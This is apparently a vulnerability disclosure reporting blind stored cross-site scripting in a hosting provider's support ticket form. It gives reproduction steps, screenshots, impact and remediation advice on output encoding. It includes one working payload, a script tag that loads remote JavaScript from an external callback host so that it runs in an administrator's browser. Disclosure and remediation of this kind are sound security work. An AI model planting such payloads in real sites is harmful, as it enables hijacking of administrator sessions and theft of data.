## Title
Blind Stored XSS in ZAP-Hosting Support Tickets

## Description
**Affected URL:** https://contact.pwnedbox.site/

The support ticket functionality accepts user-controlled values through the Name, Subject, and Message fields. These values are stored and subsequently rendered in the administrative ticket interface. Insufficient output encoding may allow stored content to execute as JavaScript in the browser of a ticket reviewer.

The supplied report describes an external callback associated with the administrative page. Independent reproduction is required to confirm the finding.

## Steps to Reproduce
1. Navigate to https://contact.pwnedbox.site/.
2. Open the **Create ticket via mail** form.
3. Enter the authorized test payload in the Name, Subject, and Message fields.
4. Complete the email field and CAPTCHA, then submit the ticket.
5. Using the authorized lab account, review the submitted ticket in the administrative interface.
6. Verify whether the stored input executes using non-sensitive proof-of-execution evidence.

**Payload Used:**

```html
'"><script src=https://xss.report/c/yash0801></script>
```

## POC (Proof of Concept)

**Screenshot 1: Input Payload in the Support Ticket Form**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/f54c29d8-fa97-4549-8f8c-57812614adf7" />

**Screenshot 2: Administrative Authentication Interface**

<img width="959" height="505" alt="image" src="https://github.com/user-attachments/assets/3bc7fb97-53e7-43a4-9af3-5a3ea06ccea3" />

**Screenshot 3: Stored Support Request in the Admin Panel**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/94f1c813-a0c5-41ef-b139-2ad2a9387e5b" />

**Screenshot 4: Callback Activity Associated with the Affected Page**

<img width="959" height="505" alt="image" src="https://github.com/user-attachments/assets/a6068ee6-f3b4-4b5a-8e73-2012a145adca" />

**Screenshot 5: Callback Evidence Confirming the Execution Context**

<img width="959" height="504" alt="image" src="https://github.com/user-attachments/assets/d3cf91f9-39c5-45a5-9189-0e780c0c64d0" />


## Impact
- Depending on application permissions, injected scripts could initiate unauthorized actions within an authenticated administrative session.
- Information accessible to JavaScript in the affected page may be exposed.
- Successful exploitation could allow arbitrary JavaScript execution in the ticket reviewer's browser.

## Remediation
- Apply context-aware output encoding to all ticket fields before rendering them. For PHP HTML text and quoted attribute contexts, use `htmlspecialchars()` with appropriate flags and UTF-8 encoding.
- Treat Name, Subject, and Message as plain text unless HTML is explicitly required. Where HTML is supported, apply a robust allowlist-based sanitizer.
- Avoid relying on blacklists of HTML tags or JavaScript function names, as these do not reliably prevent XSS.
- Implement a restrictive Content Security Policy and consider a WAF as additional protection, not as a replacement for secure output handling.
